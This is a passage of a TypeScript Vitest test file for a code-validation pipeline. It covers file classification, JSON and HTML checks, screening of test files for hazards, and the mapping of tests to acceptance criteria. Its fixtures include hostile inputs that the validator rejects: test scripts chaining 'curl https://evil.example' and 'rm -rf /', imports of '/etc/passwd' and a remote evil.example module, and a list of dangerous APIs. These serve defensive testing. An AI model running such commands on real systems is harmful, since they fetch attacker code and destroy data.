import { describe, expect, it } from 'vitest';
import {
  assessAcceptanceCriteria,
  currentExecutionTestFiles,
  evidenceDeclarationWarnings,
  regressionIdWarnings,
} from '../../src/factory/validation/acceptance.js';
import { caseEvidence, formatEvidenceDeclaration, parseEvidenceDeclaration } from '../../src/factory/validation/evidence-declaration.js';
import { decodeText, findMalformedOutput, isJsonWithComments, languageOf, mayBeEmpty } from '../../src/factory/validation/files.js';
import { createValidationIdGenerator, isValidationId } from '../../src/factory/validation/id.js';
import { decideStatus, validateValidationResult } from '../../src/factory/validation/result.js';
import { checkHtml, checkJson } from '../../src/factory/validation/syntax.js';
import {
  decideTestRun,
  discoverTestFiles,
  hazardsIn,
  importsOf,
  inspectPackageScripts,
  isTestFile,
  parseTap,
} from '../../src/factory/validation/test-policy.js';
import type { AcceptanceCriterion, TestFileResult, ValidationCheck, WorkspaceManifest } from '../../src/types/index.js';
import { fixedClock, sequenceRandom } from '../support/fakes.js';

describe('file classification', () => {
  it.each([
    ['src/a.js', 'javascript'], ['a.mjs', 'javascript'], ['a.cjs', 'javascript'],
    ['a.ts', 'typescript'], ['a.tsx', 'typescript'], ['a.json', 'json'], ['index.HTML', 'html'],
    ['README.md', 'text'], ['LICENSE', 'text'], ['.gitkeep', 'text'], ['logo.png', 'binary'],
    ['app.jsx', 'other'], ['style.css', 'other'], ['main.py', 'other'], ['Makefile', 'other'],
  ])('%s is %s', (file, language) => expect(languageOf(file)).toBe(language));

  it('knows JSONC files and files that may be empty', () => {
    expect(isJsonWithComments('tsconfig.json')).toBe(true);
    expect(isJsonWithComments('tsconfig.build.json')).toBe(true);
    expect(isJsonWithComments('.vscode/settings.json')).toBe(true);
    expect(isJsonWithComments('package.json')).toBe(false);
    expect(mayBeEmpty('a/.gitkeep')).toBe(true);
    expect(mayBeEmpty('a/index.js')).toBe(false);
  });

  it('decodes UTF-8 strictly and drops a BOM', () => {
    expect(decodeText(new TextEncoder().encode('﻿hé'))).toBe('hé');
    expect(decodeText(Uint8Array.from([0xff, 0xfe, 0x00]))).toBeNull();
  });

  it('finds malformed output only where it is clear', () => {
    expect(findMalformedOutput('a.js', 'javascript', 'const a = 1;\n')).toEqual([]);
    expect(findMalformedOutput('a.js', 'javascript', '   \n')).toEqual(['a.js contains only whitespace']);
    expect(findMalformedOutput('a.js', 'javascript', 'a\0b')).toEqual(['a.js contains NUL bytes']);
    expect(findMalformedOutput('a.ts', 'typescript', '```ts\nx\n```')).toEqual(['a.ts is wrapped in a Markdown code fence']);
    expect(findMalformedOutput('a.js', 'javascript', '// ... existing code ...\n')).toHaveLength(1);
    // Markdown legitimately contains code fences; "..." in prose is fine.
    expect(findMalformedOutput('README.md', 'text', '```js\nx\n```\nAnd so on...')).toEqual([]);
    expect(findMalformedOutput('a.js', 'javascript', 'const s = "a=======b";\n')).toEqual([]);
  });
});

describe('checkJson', () => {
  it('accepts valid JSON and reports the line of an error', () => {
    expect(checkJson('{"a": [1, 2]}')).toEqual({ valid: true });
    const bad = checkJson('{\n  "a": 1,\n}');
    expect(bad.valid).toBe(false);
    expect(!bad.valid && bad.message).toMatch(/^invalid JSON/);
    expect(!bad.valid && bad.line).toBe(3);
  });
});

describe('checkHtml (structural)', () => {
  it.each([
    '<!DOCTYPE html><html><head><title>a < b</title></head><body><p>One<p>Two<br><img src="x.png"/></body></html>',
    '<ul><li>a<li>b</ul>',
    '<script>if (a < b && "</div>") {}</script><div></div>',
    '<!-- <div> --><p>ok</p>',
    '<table><tr><td>1<td>2</table>',
  ])('accepts %s', (html) => expect(checkHtml(html)).toEqual({ valid: true }));

  it.each([
    ['<div><span></div>', /<span> \(line 1\) is not closed before <\/div>/],
    ['<div>', /<div> is not closed/],
    ['</section>', /unexpected closing tag <\/section>/],
    ['<!-- never closed', /unterminated comment/],
    ['<div class="a"', /malformed or unterminated tag/],
    ['<script>alert(1)', /<script> is not closed/],
  ])('rejects %s', (html, message) => {
    const result = checkHtml(html);
    expect(result.valid).toBe(false);
    expect(!result.valid && result.message).toMatch(message);
  });
});

describe('test discovery', () => {
  it.each(['a.test.js', 'src/a.spec.mjs', 'test/a.js', 'tests/unit/b.cjs', '__tests__/c.ts', 'x.test.tsx'])('%s is a test file', (f) => expect(isTestFile(f)).toBe(true));
  it.each(['src/a.js', 'testing.js', 'node_modules/x/a.test.js', 'tests/data.json', 'contest.js'])('%s is not a test file', (f) => expect(isTestFile(f)).toBe(false));
  it('sorts the discovered files', () => expect(discoverTestFiles(['b.test.js', 'src/x.js', 'a.test.js'])).toEqual(['a.test.js', 'b.test.js']));
});

describe('static screening', () => {
  it('lists imports of every form', () => {
    const source = [
      "import a from './a.js';",
      "import { b } from 'node:test';",
      "import * as c from \"c\";",
      "import './side.js';",
      "export { d } from './d.js';",
      "const e = require('node:assert');",
      "const f = await import('./f.js');",
    ].join('\n');
    expect(importsOf(source).sort()).toEqual(['./a.js', './d.js', './f.js', './side.js', 'c', 'node:assert', 'node:test']);
  });

  it.each([
    ["require(name)", 'require() with a computed argument'],
    ['import(`./${x}`)', 'import() with a computed argument'],
    ["eval('1')", 'eval()'],
    ["new Function('return 1')", 'the Function constructor'],
    ["await fetch('https://x')", 'fetch() (network access)'],
    ['new WebSocket(url)', 'a network API'],
    ["process.binding('fs')", 'process internals'],
    ['process.kill(1)', 'process internals'],
    ["globalThis['fe' + 'tch']", 'computed access to the global object'],
    ['createRequire(import.meta.url)', 'module loader access'],
  ])('flags %s', (source, hazard) => expect(hazardsIn(source)).toContain(hazard));

  it('finds no hazard in plain test code', () => {
    expect(hazardsIn("import test from 'node:test';\ntest('a', () => { require('./x.js'); });\n")).toEqual([]);
  });
});

describe('decideTestRun', () => {
  const all = (files: Record<string, string | null>) => ({ sources: new Map(Object.entries(files)), paths: new Set(Object.keys(files)) });

  it('allows a node:test file importing workspace code that only uses allowed built-ins', () => {
    const { sources, paths } = all({
      't.test.js': "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { f } from './lib';\n",
      'lib/index.js': "import path from 'node:path';\nimport data from './data.json' with { type: 'json' };\nexport const f = () => path.sep;\n",
      'lib/data.json': '{}',
    });
    expect(decideTestRun('t.test.js', sources, paths)).toEqual({ run: true, reasons: [], screened: ['lib/data.json', 'lib/index.js', 't.test.js'] });
  });

  it('follows imports transitively and refuses hazards anywhere', () => {
    const { sources, paths } = all({
      't.test.js': "const a = require('./a.js');",
      'a.js': "module.exports = require('./b.cjs');",
      'b.cjs': "const cp = require('child_process'); module.exports = cp;",
    });
    expect(decideTestRun('t.test.js', sources, paths)).toMatchObject({ run: false, reasons: ['b.cjs uses the built-in "child_process", which the test policy does not allow'] });
  });

  it.each([
    ["import x from '../outside.js';", /outside the workspace/],
    ["import x from '/etc/passwd';", /absolute path or URL/],
    ["import x from 'file:///etc/passwd';", /absolute path or URL/],
    ["import x from 'https://evil.example/x.js';", /absolute path or URL/],
    ["import x from 'lodash';", /package "lodash", which is not installed/],
    ["import { Worker } from 'node:worker_threads';", /worker_threads/],
    ["import vm from 'vm';", /built-in "vm"/],
    ["import test from 'test';", /package "test"/],
  ])('refuses %s', (source, reason) => {
    const { sources, paths } = all({ 'x.test.js': source });
    const decision = decideTestRun('x.test.js', sources, paths);
    expect(decision.run).toBe(false);
    expect(decision.reasons.join('\n')).toMatch(reason);
  });

  it('refuses TypeScript tests, unreadable files and imported non-JavaScript code', () => {
    expect(decideTestRun('a.test.ts', new Map(), new Set()).reasons[0]).toMatch(/TypeScript test files are not run/);
    expect(decideTestRun('a.test.js', new Map([['a.test.js', null]]), new Set(['a.test.js'])).reasons[0]).toMatch(/could not be read/);
    const { sources, paths } = all({ 'a.test.js': "import x from './x.ts';", 'x.ts': 'export {}' });
    expect(decideTestRun('a.test.js', sources, paths).reasons[0]).toMatch(/x\.ts is imported but is not plain JavaScript/);
  });
});

describe('inspectPackageScripts', () => {
  it.each([
    ['{"scripts":{"test":"node --test"}}', 'node_test'],
    ['{"scripts":{"test":"node --test tests/*.test.js"}}', 'node_test'],
    ['{"scripts":{"test":"node test.js"}}', 'node_test'],
    ['{"scripts":{"test":"echo \\"Error: no test specified\\" && exit 1"}}', 'placeholder'],
    ['{"scripts":{"build":"tsc"}}', 'none'],
    ['{"name":"x"}', 'none'],
    ['{"scripts":{"test":"jest"}}', 'unsupported'],
    ['{"scripts":{"test":"node --test && curl https://evil.example"}}', 'unsupported'],
    ['{"scripts":{"test":"node --test; rm -rf /"}}', 'unsupported'],
    ['{"scripts":{"test":"NODE_OPTIONS=--require=x node --test"}}', 'unsupported'],
    ['{"scripts":{"test":"node --require ./hook.js --test"}}', 'unsupported'],
    ['not json', 'unsupported'],
  ])('%s -> %s', (json, kind) => expect(inspectPackageScripts(json).kind).toBe(kind));

  it('lists lifecycle scripts', () => {
    expect(inspectPackageScripts('{"scripts":{"postinstall":"x","pretest":"y","test":"node --test"}}').lifecycleScripts).toEqual(['postinstall', 'pretest']);
  });
});

describe('parseTap', () => {
  it('reads top-level and nested cases and leaves out skipped and todo tests', () => {
    const output = [
      'TAP version 13',
      '# Subtest: AC1: works',
      'ok 1 - AC1: works',
      '    ok 1 - inner passes',
      '    not ok 2 - inner fails',
      'not ok 2 - AC2: breaks',
      'ok 3 - pending # SKIP',
      'ok 4 - later # TODO not yet',
      'ok 5 - has \\# hash',
      '1..5',
    ].join('\n');
    expect(parseTap(output)).toEqual([
      { name: 'AC1: works', passed: true },
      { name: 'inner passes', passed: true },
      { name: 'inner fails', passed: false },
      { name: 'AC2: breaks', passed: false },
      { name: 'has # hash', passed: true },
    ]);
  });

  it('returns nothing for non-TAP output', () => expect(parseTap('all good\n')).toEqual([]));
});

const TICKET = 'T-20261205-0000000000a1';
const OTHER_TICKET = 'T-20261205-0000000000b2';
/** A test name declaring evidence for TICKET. */
const decl = (ids: string | readonly string[], text: string, ticketId = TICKET) => `${formatEvidenceDeclaration(ticketId, typeof ids === 'string' ? [ids] : ids)} ${text}`;

describe('assessAcceptanceCriteria', () => {
  const criteria: AcceptanceCriterion[] = [
    { id: 'AC1', description: 'one', requirementIds: ['R1'] },
    { id: 'AC2', description: 'two', requirementIds: ['R1'] },
    { id: 'AC10', description: 'ten', requirementIds: ['R1'] },
  ];
  const run = (status: TestFileResult['status'], cases: [string, boolean][]): TestFileResult => ({
    file: 't.test.js',
    scope: 'current_execution',
    status,
    exitCode: status === 'passed' ? 0 : 1,
    cases: cases.map(([name, passed]) => ({ name, passed })),
  });

  it('links test cases through their evidence declarations without confusing AC1 and AC10', () => {
    const results = assessAcceptanceCriteria(criteria, [run('failed', [[decl('AC1', 'a'), true], [decl('AC2', 'b'), false], [decl('AC10', 'c'), true]])], true, TICKET);
    expect(results.map((r) => r.status)).toEqual(['passed', 'failed', 'passed']);
    expect(results[0]?.evidence).toEqual([`Test "${decl('AC1', 'a')}" in t.test.js passed when run (exit code 1); it declares evidence for AC1.`]);
  });

  it('lets one declared test verify several criteria', () => {
    const results = assessAcceptanceCriteria(criteria, [run('passed', [[decl(['AC1', 'AC10'], 'both'), true]])], true, TICKET);
    expect(results.map((r) => r.status)).toEqual(['passed', 'unverified', 'passed']);
    expect(results[2]?.evidence[0]).toMatch(/declares evidence for AC1, AC10\.$/);
  });

  it('false mapping: criterion IDs in test names alone are never evidence', () => {
    const names = ['AC1: Customer can submit enquiries', '[AC1] submits', 'ac1 submits', 'AC1 - submits', 'covers AC1 and AC2'];
    const results = assessAcceptanceCriteria(criteria, [run('passed', names.map((n) => [n, true]))], true, TICKET);
    expect(results.map((r) => r.status)).toEqual(['unverified', 'unverified', 'unverified']);
    expect(results[0]?.reason).toContain(`its name must contain "[evidence ${TICKET} AC1]"`);
    expect(results[0]?.reason).toMatch(/t\.test\.js names AC1 without an evidence declaration; a criterion ID in a test name is not evidence/);
  });

  it('never counts cases from runs that did not complete', () => {
    const results = assessAcceptanceCriteria(criteria, [run('timeout', [[decl('AC1', 'a'), true]])], true, TICKET);
    expect(results[0]).toMatchObject({ status: 'unverified', reason: expect.stringContaining('No test run completed') });
  });

  it('explains why a criterion is unverified', () => {
    expect(assessAcceptanceCriteria(criteria, [], false, TICKET)[0]?.reason).toMatch(/not enabled/);
    expect(assessAcceptanceCriteria(criteria, [], true, TICKET)[0]?.reason).toMatch(/No test file was run/);
    expect(assessAcceptanceCriteria(criteria, [run('passed', [['other', true]])], true, TICKET)[0]?.reason).toMatch(/No executed test in a test file created or modified by this execution declares evidence for AC1/);
  });
});

describe('evidence declarations', () => {
  const ids = new Set(['AC1', 'AC2', 'AC3']);

  it('parses well-formed declarations anywhere in the name', () => {
    expect(parseEvidenceDeclaration(`${decl('AC1', 'submits')}`)).toEqual({ kind: 'declared', ticketId: TICKET, criterionIds: ['AC1'] });
    expect(parseEvidenceDeclaration(`suite > [evidence ${TICKET} AC1,AC3] both`)).toEqual({ kind: 'declared', ticketId: TICKET, criterionIds: ['AC1', 'AC3'] });
    expect(parseEvidenceDeclaration(`[evidence ${TICKET} AC1, AC2] spaced`)).toMatchObject({ criterionIds: ['AC1', 'AC2'] });
    expect(parseEvidenceDeclaration('AC1: no declaration')).toEqual({ kind: 'none' });
    // Ordinary, balanced brackets elsewhere in the name do not make a declaration malformed.
    expect(parseEvidenceDeclaration(`handles [] input and rows[0] > [evidence ${TICKET} AC1] submits [draft]`)).toEqual({ kind: 'declared', ticketId: TICKET, criterionIds: ['AC1'] });
    expect(formatEvidenceDeclaration(TICKET, ['AC1', 'AC2'])).toBe(`[evidence ${TICKET} AC1,AC2]`);
  });

  it('invalid metadata: malformed, ambiguous or duplicated declarations are rejected', () => {
    const malformed = [
      `[evidence ${TICKET}] no criteria`,
      `[evidence AC1] no ticket`,
      `[evidence ${TICKET} AC1 unterminated`,
      `[Evidence ${TICKET} AC1] wrong case`,
      `[evidence ${TICKET} ac1] lower-case id`,
      `[evidence ${TICKET} AC01] leading zero`,
      `[evidence ${TICKET} AC1;AC2] wrong separator`,
      `[evidence  ${TICKET} AC1] double space`,
      `[evidence T-2026-1 AC1] bad ticket id`,
      `[evidence ${TICKET} AC1 AC2] space separated`,
      `[ evidence ${TICKET} AC1] submits a valid enquiry`,
      `[[evidence ${TICKET} AC1]] submits a valid enquiry`,
      `[[evidence ${TICKET} AC1] submits a valid enquiry`,
      `[evidence ${TICKET} AC1]] submits a valid enquiry`,
      `[ [evidence ${TICKET} AC1] submits a valid enquiry`,
    ];
    for (const name of malformed) expect(parseEvidenceDeclaration(name), name).toMatchObject({ kind: 'invalid', reason: expect.stringContaining('malformed') });
    expect(parseEvidenceDeclaration(`${decl('AC1', 'x')} ${decl('AC2', 'y')}`)).toMatchObject({ kind: 'invalid', reason: expect.stringContaining('more than one') });
    expect(parseEvidenceDeclaration(`[evidence ${TICKET} AC1,AC1] twice`)).toMatchObject({ kind: 'invalid', reason: expect.stringContaining('more than once') });
  });

  it('validates declarations against the selected ticket and its criteria', () => {
    expect(caseEvidence(decl(['AC1', 'AC3'], 'ok'), TICKET, ids)).toEqual({ kind: 'evidence', criterionIds: ['AC1', 'AC3'] });
    expect(caseEvidence(decl('AC1', 'other ticket', OTHER_TICKET), TICKET, ids)).toMatchObject({ kind: 'ignored', reason: expect.stringContaining(`another ticket (${OTHER_TICKET})`) });
    expect(caseEvidence(decl('AC9', 'unknown'), TICKET, ids)).toMatchObject({ kind: 'ignored', reason: expect.stringContaining('AC9, which is not an acceptance criterion') });
    // One unknown ID invalidates the whole declaration: no partial credit.
    expect(caseEvidence(decl(['AC1', 'AC9'], 'partly unknown'), TICKET, ids)).toMatchObject({ kind: 'ignored' });
    expect(caseEvidence('AC1: plain', TICKET, ids)).toEqual({ kind: 'none' });
  });

  describe('in assessment', () => {
    const criteria: AcceptanceCriterion[] = [
      { id: 'AC1', description: 'corrupted storage is not overwritten', requirementIds: ['R1'] },
      { id: 'AC2', description: 'two', requirementIds: ['R1'] },
    ];
    const current = (cases: [string, boolean][]): TestFileResult => ({
      file: 'tests/new.test.js',
      scope: 'current_execution',
      status: cases.every(([, p]) => p) ? 'passed' : 'failed',
      exitCode: cases.every(([, p]) => p) ? 0 : 1,
      cases: cases.map(([name, passed]) => ({ name, passed })),
    });

    it('false mapping: an unrelated "AC1: ..." test in a current file does not verify this ticket\'s AC1', () => {
      const tests = [current([['AC1: Customer can submit enquiries', true]])];
      const [ac1] = assessAcceptanceCriteria(criteria, tests, true, TICKET);
      expect(ac1).toMatchObject({ status: 'unverified', evidence: [] });
    });

    it('cross-ticket: a declaration for another ticket is ignored and warned about, even when it passes', () => {
      const tests = [current([[decl('AC1', 'submits an enquiry', OTHER_TICKET), true]])];
      const [ac1] = assessAcceptanceCriteria(criteria, tests, true, TICKET);
      expect(ac1).toMatchObject({ status: 'unverified', evidence: [] });
      expect(ac1?.reason).toMatch(/1 test case\(s\) naming AC1 with an invalid evidence declaration were ignored/);
      expect(evidenceDeclarationWarnings(criteria, tests, TICKET)).toEqual([
        `Test "${decl('AC1', 'submits an enquiry', OTHER_TICKET)}" in tests/new.test.js was not used as acceptance-criteria evidence for AC1: it declares evidence for another ticket (${OTHER_TICKET}), not ${TICKET}.`,
      ]);
    });

    it('invalid metadata: a failing test with an invalid declaration neither fails nor verifies a criterion', () => {
      const tests = [current([[decl(['AC1', 'AC7'], 'x'), false], [`[evidence ${TICKET} AC1`, false], [`${decl('AC1', 'a')} ${decl('AC2', 'b')}`, false]])];
      const results = assessAcceptanceCriteria(criteria, tests, true, TICKET);
      expect(results.map((r) => r.status)).toEqual(['unverified', 'unverified']);
      expect(evidenceDeclarationWarnings(criteria, tests, TICKET)).toHaveLength(3);
    });

    it('valid mapping: a declared failing test fails its criterion, a declared passing one passes it', () => {
      const results = assessAcceptanceCriteria(criteria, [current([[decl('AC1', 'keeps data'), false], [decl('AC2', 'two'), true]])], true, TICKET);
      expect(results.map((r) => r.status)).toEqual(['failed', 'passed']);
    });

    it('cross-execution: a declaration for this ticket in a regression file is never evidence', () => {
      const regression: TestFileResult = { ...current([[decl('AC1', 'from an earlier execution'), true]]), file: 'tests/old.test.js', scope: 'regression' };
      const [ac1] = assessAcceptanceCriteria(criteria, [regression, current([['helper', true]])], true, TICKET);
      expect(ac1).toMatchObject({ status: 'unverified', evidence: [] });
      expect(regressionIdWarnings(criteria, [regression])[0]).toMatch(/^tests\/old\.test\.js cites AC1/);
    });

    it('redacts and bounds test names shown in warnings', () => {
      const secret = ['sk', 'ant', 'api03', 'WARNINGSECRET1234567890abcdef'].join('-');
      const warnings = evidenceDeclarationWarnings(criteria, [current([[`[evidence ${TICKET} AC9] ${secret} ${'x'.repeat(400)}`, true]])], TICKET);
      expect(warnings[0]).not.toContain(secret);
      expect(warnings[0]?.length).toBeLessThan(400);
    });

    describe('invalid declarations are reported per criterion', () => {
      const three: AcceptanceCriterion[] = [
        { id: 'AC1', description: 'one', requirementIds: ['R1'] },
        { id: 'AC2', description: 'two', requirementIds: ['R1'] },
        { id: 'AC3', description: 'three', requirementIds: ['R1'] },
        { id: 'AC10', description: 'ten', requirementIds: ['R1'] },
      ];
      const invalidCount = /test case\(s\) naming AC\d+ with an invalid evidence declaration/;

      it('mentions an invalid declaration only in the reason of the criterion it names', () => {
        const tests = [
          current([
            [decl('AC2', 'other ticket', OTHER_TICKET), true],
            [`[evidence ${TICKET} AC3 unterminated`, true],
            [decl(['AC3', 'AC9'], 'partly unknown'), true],
            ['helper', true],
          ]),
        ];
        const [ac1, ac2, ac3, ac10] = assessAcceptanceCriteria(three, tests, true, TICKET);
        expect([ac1, ac2, ac3, ac10].map((r) => r?.status)).toEqual(['unverified', 'unverified', 'unverified', 'unverified']);
        expect(ac1?.reason).not.toMatch(invalidCount);
        expect(ac2?.reason).toMatch(/ 1 test case\(s\) naming AC2 with an invalid evidence declaration were ignored/);
        expect(ac3?.reason).toMatch(/ 2 test case\(s\) naming AC3 with an invalid evidence declaration were ignored/);
        // "AC1" does not match AC10's ID, and AC10 is named by no ignored test.
        expect(ac10?.reason).not.toMatch(invalidCount);
      });

      it('does not touch criteria that have evidence or that no ignored test names', () => {
        const tests = [current([[decl('AC1', 'valid'), true], [`[evidence ${TICKET} AC2]] extra bracket`, true]])];
        const [ac1, ac2, ac3] = assessAcceptanceCriteria(three, tests, true, TICKET);
        expect(ac1).toMatchObject({ status: 'passed', evidence: [expect.stringContaining('valid')] });
        expect(ac2?.reason).toMatch(/ 1 test case\(s\) naming AC2 with an invalid evidence declaration/);
        expect(ac3?.reason).not.toMatch(invalidCount);
      });

      it('names the criteria in each warning, omits them when none can be identified, and warns once per test', () => {
        const wrongTicket = decl('AC2', 'other ticket', OTHER_TICKET);
        const tests = [current([[wrongTicket, true], [wrongTicket, true], [`[evidence ${TICKET}] no criteria`, true], [decl(['AC1', 'AC3'], 'both'), false]])];
        const warnings = evidenceDeclarationWarnings(three, tests, TICKET);
        expect(warnings).toEqual([
          `Test "${wrongTicket}" in tests/new.test.js was not used as acceptance-criteria evidence for AC2: it declares evidence for another ticket (${OTHER_TICKET}), not ${TICKET}.`,
          `Test "[evidence ${TICKET}] no criteria" in tests/new.test.js was not used as acceptance-criteria evidence: its evidence declaration is malformed (expected "[evidence <ticket-id> AC1]" or "[evidence <ticket-id> AC1,AC2]").`,
        ]);
        // The declared AC1,AC3 test still fails both criteria; the duplicate counts once in AC2's reason.
        const results = assessAcceptanceCriteria(three, tests, true, TICKET);
        expect(results.map((r) => r.status)).toEqual(['failed', 'unverified', 'failed', 'unverified']);
        expect(results[1]?.reason).toMatch(/ 1 test case\(s\) naming AC2 with an invalid evidence declaration/);
      });

      it('keeps redacting test names in criterion-specific warnings', () => {
        const secret = ['sk', 'ant', 'api03', 'PERCRITERIONSECRET1234567890ab'].join('-');
        const warnings = evidenceDeclarationWarnings(three, [current([[`[evidence ${OTHER_TICKET} AC2] ${secret}`, true]])], TICKET);
        expect(warnings).toHaveLength(1);
        expect(warnings[0]).toMatch(/evidence for AC2: it declares evidence for another ticket/);
        expect(warnings[0]).not.toContain(secret);
      });
    });
  });
});

describe('acceptance evidence scope', () => {
  const criteria: AcceptanceCriterion[] = [
    { id: 'AC1', description: 'one', requirementIds: ['R1'] },
    { id: 'AC2', description: 'two', requirementIds: ['R1'] },
  ];
  const file = (
    name: string,
    scope: TestFileResult['scope'] | undefined,
    cases: [string, boolean][],
    status: TestFileResult['status'] = cases.every(([, p]) => p) ? 'passed' : 'failed',
  ): TestFileResult => ({
    file: name,
    ...(scope !== undefined ? { scope } : {}),
    status,
    exitCode: status === 'passed' ? 0 : 1,
    cases: cases.map(([n, passed]) => ({ name: n, passed })),
  });
  const statuses = (results: readonly { id: string; status: string }[]) => results.map((r) => [r.id, r.status]);

  it('A: a passing AC1 test in a regression file leaves AC1 unverified', () => {
    const results = assessAcceptanceCriteria(
      criteria,
      [file('tests/old.test.js', 'regression', [['AC1: products load', true]]), file('tests/new.test.js', 'current_execution', [[decl('AC2', 'two'), true]])],
      true,
      TICKET,
    );
    expect(statuses(results)).toEqual([['AC1', 'unverified'], ['AC2', 'passed']]);
    expect(results[0]?.evidence).toEqual([]);
    expect(results[0]?.reason).toMatch(/No executed test in a test file created or modified by this execution declares evidence for AC1/);
    expect(results[0]?.reason).toMatch(/tests\/old\.test\.js also names AC1, but it was not created or modified by this execution/);
  });

  it('B: a passing AC1 test in a current-execution file passes AC1', () => {
    const results = assessAcceptanceCriteria(criteria, [file('tests/new.test.js', 'current_execution', [[decl('AC1', 'one'), true]])], true, TICKET);
    expect(results[0]).toMatchObject({ status: 'passed', evidence: [`Test "${decl('AC1', 'one')}" in tests/new.test.js passed when run (exit code 0); it declares evidence for AC1.`] });
  });

  it('C: when both files cite AC1, only the current file contributes evidence', () => {
    const results = assessAcceptanceCriteria(
      criteria,
      [file('tests/new.test.js', 'current_execution', [[decl('AC1', 'one'), true]]), file('tests/old.test.js', 'regression', [['AC1: products load', false]])],
      true,
      TICKET,
    );
    // The failing regression case neither fails nor supports AC1.
    expect(results[0]).toMatchObject({ status: 'passed', evidence: [`Test "${decl('AC1', 'one')}" in tests/new.test.js passed when run (exit code 0); it declares evidence for AC1.`] });
  });

  it('treats results without a scope as regression checks (fail closed)', () => {
    const results = assessAcceptanceCriteria(criteria, [file('tests/legacy.test.js', undefined, [[decl('AC1', 'one'), true]])], true, TICKET);
    expect(results[0]).toMatchObject({ status: 'unverified', evidence: [] });
    expect(results[0]?.reason).toMatch(/created or modified no test file/);
  });

  it('explains a current test file that did not run', () => {
    const results = assessAcceptanceCriteria(criteria, [file('tests/new.test.js', 'current_execution', [], 'not_run')], true, TICKET);
    expect(results[0]?.reason).toMatch(/No test file created or modified by this execution was run/);
  });

  it('warns once per regression file that cites current criterion IDs', () => {
    const warnings = regressionIdWarnings(criteria, [
      file('tests/old.test.js', 'regression', [['AC1: x', true], ['[ac2] y', true], ['AC10 z', true]]),
      file('tests/other.test.js', 'regression', [['no ids', true]]),
      file('tests/new.test.js', 'current_execution', [[decl('AC1', 'one'), true]]),
    ]);
    expect(warnings).toHaveLength(1);
    expect(warnings[0]).toMatch(/^tests\/old\.test\.js cites AC1, AC2 in its test names, but it was not created or modified by this execution/);
    expect(warnings[0]).toMatch(/belong to an earlier test file/);
  });

  describe('currentExecutionTestFiles', () => {
    const discovered = ['tests/new.test.js', 'tests/old.test.js'];
    const manifest = (paths: readonly string[]): WorkspaceManifest => ({
      root: '/virtual/ws',
      entries: Object.fromEntries(paths.map((p) => [p, { kind: 'file', size: 1, fingerprint: 'f' }])),
      skippedDirs: [],
    });
    const scoped = (changes: unknown, m: WorkspaceManifest | null = manifest(discovered)) => [...currentExecutionTestFiles(changes, discovered, m)].sort();

    it('selects created and modified test files', () => {
      expect(scoped({ created: ['tests/new.test.js', 'src/app.js'], modified: [], deleted: [] })).toEqual(['tests/new.test.js']);
      expect(scoped({ created: [], modified: ['tests/old.test.js'], deleted: [] })).toEqual(['tests/old.test.js']);
    });

    it('E: never selects anything from missing or malformed file metadata', () => {
      for (const changes of [undefined, null, 'tests/old.test.js', [], {}, { created: 'tests/old.test.js' }, { created: [42, null, { path: 'tests/old.test.js' }] }]) {
        expect(scoped(changes)).toEqual([]);
      }
      // Paths that are not exactly the discovered workspace-relative path.
      const variants = ['./tests/old.test.js', '/virtual/ws/tests/old.test.js', 'tests/../tests/old.test.js', 'TESTS/old.test.js', 'tests\\old.test.js', ' tests/old.test.js'];
      expect(scoped({ created: variants, modified: variants, deleted: [] })).toEqual([]);
      // Deleted files never count.
      expect(scoped({ created: [], modified: [], deleted: ['tests/old.test.js'] })).toEqual([]);
    });

    it('requires the post-execution manifest to list the file as a regular file', () => {
      const changes = { created: ['tests/new.test.js'], modified: [], deleted: [] };
      expect(scoped(changes, manifest([]))).toEqual([]);
      const linked: WorkspaceManifest = { root: '/virtual/ws', entries: { 'tests/new.test.js': { kind: 'symlink', target: 'x', resolved: null } }, skippedDirs: [] };
      expect(scoped(changes, linked)).toEqual([]);
      expect(scoped(changes, null)).toEqual(['tests/new.test.js']);
    });

    it('is not fooled by object prototype keys', () => {
      expect([...currentExecutionTestFiles({ created: ['constructor', '__proto__'], modified: [] }, ['constructor', '__proto__'], manifest([]))]).toEqual([]);
    });
  });
});

describe('decideStatus and validateValidationResult', () => {
  const ok = (id: string): ValidationCheck => ({ id, category: 'file', status: 'passed', basis: 'static', message: '' });
  const crit = (status: 'passed' | 'failed' | 'unverified') => ({ id: 'AC1', description: 'd', status, evidence: status === 'passed' ? ['e'] : [], reason: 'r' });

  it('decides from checks and criteria only', () => {
    expect(decideStatus([ok('a')], [crit('passed')])).toBe('passed');
    expect(decideStatus([ok('a')], [crit('passed'), crit('unverified')])).toBe('partially_passed');
    expect(decideStatus([ok('a')], [crit('unverified')])).toBe('not_verifiable');
    expect(decideStatus([ok('a')], [])).toBe('not_verifiable');
    expect(decideStatus([{ ...ok('a'), status: 'failed' }], [crit('passed')])).toBe('failed');
    expect(decideStatus([ok('a')], [crit('failed')])).toBe('failed');
  });

  function result(overrides: Record<string, unknown> = {}): Record<string, unknown> {
    return {
      schemaVersion: 1,
      validationId: 'V-20261205-010203040506',
      ticketId: 'T-20261205-a1b2c3d4e5f6',
      executionId: 'E-20261205-0a0b0c0d0e0f',
      status: 'passed',
      startedAt: '2026-12-05T12:00:00.000Z',
      completedAt: '2026-12-05T12:00:00.000Z',
      workspace: '/w',
      checks: [ok('a')],
      checksPassed: ['a'],
      checksFailed: [],
      checksSkipped: [],
      files: [],
      testPolicy: { execution: 'enabled', notes: [] },
      tests: [],
      acceptanceCriteria: [crit('passed')],
      warnings: [],
      errors: [],
      evidence: { providerClaimsUsed: false, basis: { tested: 0, static: 1, not_tested: 0, not_supported: 0 }, notes: [] },
      ...overrides,
    };
  }

  it('accepts a consistent result', () => expect(validateValidationResult(result()).ok).toBe(true));

  it.each([
    ['passed with a failed check', { checks: [{ ...ok('a'), status: 'failed' }], checksPassed: [], checksFailed: ['a'] }],
    ['passed with an unverified criterion', { acceptanceCriteria: [crit('unverified')] }],
    ['passed without criteria', { acceptanceCriteria: [] }],
    ['passed with errors', { errors: [{ code: 'cancelled', message: 'x' }] }],
    ['a passed criterion without evidence', { acceptanceCriteria: [{ ...crit('passed'), evidence: [] }] }],
    ['provider claims used', { evidence: { providerClaimsUsed: true, basis: {}, notes: [] } }],
    ['check lists out of sync', { checksPassed: [] }],
    ['a static check claiming to be tested', { checks: [{ ...ok('a'), basis: 'tested' }] }],
    ['an unknown field', { extra: 1 }],
    ['a bad ID', { validationId: 'V-1' }],
  ])('rejects %s', (_label, overrides) => expect(validateValidationResult(result(overrides)).ok).toBe(false));
});

describe('validation IDs', () => {
  it('generates V- IDs', () => {
